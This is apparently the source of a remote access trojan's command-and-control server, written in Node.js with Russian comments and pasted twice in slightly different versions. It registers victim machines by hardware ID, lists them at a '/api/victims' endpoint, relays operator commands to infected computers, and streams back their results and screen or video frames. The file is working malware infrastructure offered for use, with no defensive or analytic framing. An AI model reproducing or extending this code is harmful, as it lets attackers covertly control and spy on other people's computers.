const express = require('express');
const http = require('http');
const WebSocket = require('ws');

const API_KEY = process.env.API_KEY || 'webrat-secret-key-2026';

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server, maxPayload: 10 * 1024 * 1024 });

app.use(express.static(__dirname));
app.use(express.json({ limit: '10mb' }));

const clients = new Map();
const watchers = new Map();
let pending = [];

const OFFLINE_CHECK_MS = 500;
const OFFLINE_AFTER_MS = 1500;   // 3 × 0.5 сек
const PENDING_TTL_MS   = 5000;

app.post('/api/register', async (req, res) => {
    const b = req.body || {};
    if (b.key !== API_KEY) return res.status(403).json({ error: 'forbidden' });

    const hwid = b.hwid || b.uid;
    if (!hwid) return res.status(400).json({ error: 'hwid required' });

    let c = clients.get(hwid);
    if (!c) {
        c = { hwid, pcName: b.pcName || 'Unknown', ip: b.ip || '0.0.0.0',
              publicIp: b.publicIp || '', os: b.os || 'N/A',
              country: 'N/A', countryCode: '', status: 'online',
              lastSeen: Date.now(), ws: null };
        clients.set(hwid, c);
    } else {
        c.pcName = b.pcName || c.pcName;
        c.ip = b.ip || c.ip;
        c.publicIp = b.publicIp || c.publicIp;
        c.os = b.os || c.os;
        c.lastSeen = Date.now();
        c.status = 'online';
    }
    res.json({ ok: true });
});

app.get('/api/victims', (req, res) => {
    res.json([...clients.values()].map(c => ({
        hwid: c.hwid, pcName: c.pcName, ip: c.ip, publicIp: c.publicIp,
        os: c.os, country: c.country, countryCode: c.countryCode,
        status: c.status, lastSeen: c.lastSeen
    })));
});

setInterval(() => {
    const now = Date.now();
    for (const c of clients.values()) {
        c.status = (now - c.lastSeen <= OFFLINE_AFTER_MS) ? 'online' : 'offline';
    }
    pending = pending.filter(p => now - p.ts < PENDING_TTL_MS);
}, OFFLINE_CHECK_MS);

wss.on('connection', (ws) => {
    ws.role = 'viewer';
    ws.hwid = null;

    ws.on('message', (data) => {
        let msg;
        try { msg = JSON.parse(data.toString()); } catch { return; }

        if (msg.type === 'register') {
            if (msg.key !== API_KEY) { ws.close(); return; }
            ws.role = 'client';
            ws.hwid = msg.hwid;
            const c = clients.get(ws.hwid);
            if (c) { c.ws = ws; c.status = 'online'; c.lastSeen = Date.now(); }
            ws.send(JSON.stringify({ type: 'registered', hwid: ws.hwid }));
            pending = pending.filter(p => {
                if (p.hwid === ws.hwid) {
                    ws.send(JSON.stringify({ type: 'command', id: p.id, cmd: p.cmd, payload: p.payload, streamId: p.streamId }));
                    return false;
                }
                return true;
            });
            return;
        }

        if (msg.type === 'ping') {
            const c = clients.get(msg.hwid);
            if (c) { c.lastSeen = Date.now(); c.status = 'online'; }
            return;
        }

        if (msg.type === 'watch') {
            ws.role = 'viewer'; ws.hwid = msg.hwid;
            if (!watchers.has(msg.hwid)) watchers.set(msg.hwid, new Set());
            watchers.get(msg.hwid).add(ws);
            return;
        }

        if (msg.type === 'unwatch') {
            if (ws.hwid && watchers.has(ws.hwid)) watchers.get(ws.hwid).delete(ws);
            ws.hwid = null; return;
        }

        if (ws.role === 'viewer' && msg.type === 'command') {
            if (msg.key !== API_KEY) return; // без ключа — полный игнор
            const c = clients.get(msg.hwid);
            const cmd = { type: 'command', id: msg.id, cmd: msg.cmd, payload: msg.payload, streamId: msg.streamId };
            if (c && c.ws && c.ws.readyState === 1) c.ws.send(JSON.stringify(cmd));
            else pending.push({ hwid: msg.hwid, id: msg.id, cmd: msg.cmd, payload: msg.payload, streamId: msg.streamId, ts: Date.now() });
            return;
        }

        if (ws.role === 'client' && msg.type === 'result') {
            const set = watchers.get(ws.hwid);
            if (set) {
                const out = JSON.stringify({ type: 'result', id: msg.id, cmd: msg.cmd, data: msg.data });
                set.forEach(v => { if (v.readyState === 1) v.send(out); });
            }
            return;
        }

        if (ws.role === 'client' && msg.type === 'frame') {
            const set = watchers.get(ws.hwid);
            if (!set || set.size === 0) return;
            const out = JSON.stringify({ type: 'frame', stream: msg.stream, streamId: msg.streamId, data: msg.data });
            set.forEach(v => { if (v.readyState === 1) v.send(out); });
            return;
        }
    });

    ws.on('close', () => {
        if (ws.role === 'client' && ws.hwid) {
            const c = clients.get(ws.hwid);
            if (c) { c.ws = null; c.status = 'offline'; }
        }
        if (ws.role === 'viewer' && ws.hwid && watchers.has(ws.hwid)) {
            watchers.get(ws.hwid).delete(ws);
        }
    });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => console.log(`Сервер запущен на порту ${PORT}`));const express = require('express');
const http = require('http');
const WebSocket = require('ws');

const API_KEY = process.env.API_KEY || 'webrat-secret-key-2026';

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server, maxPayload: 10 * 1024 * 1024 });

app.use(express.static(__dirname));
app.use(express.json({ limit: '10mb' }));

const clients = new Map();
const watchers = new Map();
let pending = [];

const OFFLINE_CHECK_MS = 500;
const OFFLINE_AFTER_MS = 1500;
const PENDING_TTL_MS = 5000;

app.post('/api/register', async (req, res) => {
    const b = req.body || {};
    const key = b.key;
    if (key !== API_KEY) return res.status(403).json({ error: 'forbidden' });

    const hwid = b.hwid || b.uid;
    if (!hwid) return res.status(400).json({ error: 'hwid required' });

    let c = clients.get(hwid);
    if (!c) {
        c = { hwid, pcName: b.pcName || 'Unknown', ip: b.ip || '0.0.0.0',
              publicIp: b.publicIp || '', os: b.os || 'N/A',
              country: 'N/A', countryCode: '', status: 'online',
              lastSeen: Date.now(), ws: null };
        clients.set(hwid, c);
    } else {
        c.pcName = b.pcName || c.pcName;
        c.ip = b.ip || c.ip;
        c.publicIp = b.publicIp || c.publicIp;
        c.os = b.os || c.os;
        c.lastSeen = Date.now();
        c.status = 'online';
    }
    res.json({ ok: true });
});

app.get('/api/victims', (req, res) => {
    res.json([...clients.values()].map(c => ({
        hwid: c.hwid, pcName: c.pcName, ip: c.ip, publicIp: c.publicIp,
        os: c.os, country: c.country, countryCode: c.countryCode,
        status: c.status, lastSeen: c.lastSeen
    })));
});

setInterval(() => {
    const now = Date.now();
    for (const c of clients.values()) {
        c.status = (now - c.lastSeen <= OFFLINE_AFTER_MS) ? 'online' : 'offline';
    }
    pending = pending.filter(p => now - p.ts < PENDING_TTL_MS);
}, OFFLINE_CHECK_MS);

wss.on('connection', (ws) => {
    ws.role = 'viewer';
    ws.hwid = null;
    ws.authed = false;

    ws.on('message', (data) => {
        let msg;
        try { msg = JSON.parse(data.toString()); } catch { return; }

        if (msg.type === 'register') {
            if (msg.key !== API_KEY) { ws.close(); return; }
            ws.role = 'client';
            ws.authed = true;
            ws.hwid = msg.hwid;
            const c = clients.get(ws.hwid);
            if (c) { c.ws = ws; c.status = 'online'; c.lastSeen = Date.now(); }
            ws.send(JSON.stringify({ type: 'registered', hwid: ws.hwid }));
            pending = pending.filter(p => {
                if (p.hwid === ws.hwid) {
                    ws.send(JSON.stringify({ type: 'command', id: p.id, cmd: p.cmd, payload: p.payload, streamId: p.streamId }));
                    return false;
                }
                return true;
            });
            return;
        }

        if (msg.type === 'ping') {
            const c = clients.get(msg.hwid);
            if (c) { c.lastSeen = Date.now(); c.status = 'online'; }
            return;
        }

        if (msg.type === 'watch') {
            ws.role = 'viewer';
            ws.hwid = msg.hwid;
            if (!watchers.has(msg.hwid)) watchers.set(msg.hwid, new Set());
            watchers.get(msg.hwid).add(ws);
            return;
        }

        if (msg.type === 'unwatch') {
            if (ws.hwid && watchers.has(ws.hwid)) watchers.get(ws.hwid).delete(ws);
            ws.hwid = null; return;
        }

        if (ws.role === 'viewer' && msg.type === 'command') {
            if (msg.key !== API_KEY) return; // без ключа — игнор
            const c = clients.get(msg.hwid);
            const cmd = { type: 'command', id: msg.id, cmd: msg.cmd, payload: msg.payload, streamId: msg.streamId };
            if (c && c.ws && c.ws.readyState === 1) c.ws.send(JSON.stringify(cmd));
            else pending.push({ hwid: msg.hwid, id: msg.id, cmd: msg.cmd, payload: msg.payload, streamId: msg.streamId, ts: Date.now() });
            return;
        }

        if (ws.role === 'client' && msg.type === 'result') {
            const set = watchers.get(ws.hwid);
            if (set) {
                const out = JSON.stringify({ type: 'result', id: msg.id, cmd: msg.cmd, data: msg.data });
                set.forEach(v => { if (v.readyState === 1) v.send(out); });
            }
            return;
        }

        if (ws.role === 'client' && msg.type === 'frame') {
            const set = watchers.get(ws.hwid);
            if (!set || set.size === 0) return; // никому не нужно — дроп
            const out = JSON.stringify({ type: 'frame', stream: msg.stream, streamId: msg.streamId, data: msg.data });
            set.forEach(v => { if (v.readyState === 1) v.send(out); });
            return;
        }
    });

    ws.on('close', () => {
        if (ws.role === 'client' && ws.hwid) {
            const c = clients.get(ws.hwid);
            if (c) { c.ws = null; c.status = 'offline'; }
        }
        if (ws.role === 'viewer' && ws.hwid && watchers.has(ws.hwid)) {
            watchers.get(ws.hwid).delete(ws);
        }
    });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => console.log(`Сервер запущен на порту ${PORT}`));
